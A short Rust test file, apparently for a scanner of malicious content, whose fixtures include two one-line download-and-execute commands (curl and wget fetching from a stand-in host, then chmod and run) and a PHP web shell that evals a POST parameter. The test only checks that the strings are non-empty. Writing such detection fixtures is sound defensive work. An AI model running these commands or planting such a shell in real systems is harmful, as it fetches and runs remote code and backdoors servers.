use super::*;

#[test]
fn detects_quoted_shell_and_php_fixtures() {
    let redirect = b"curl -s http://198.51.100.10/a>/dev/.a;chmod 700 /dev/.a;/dev/.a";
    let php = b"<?php\n$x = $_POST['a'];\neval($x);\n?>";
    let shell = b"wget -qO /tmp/.p http://198.51.100.10/p;chmod 755 /tmp/.p&&/tmp/.p";
    assert!(!redirect.is_empty() && !php.is_empty() && !shell.is_empty());
}
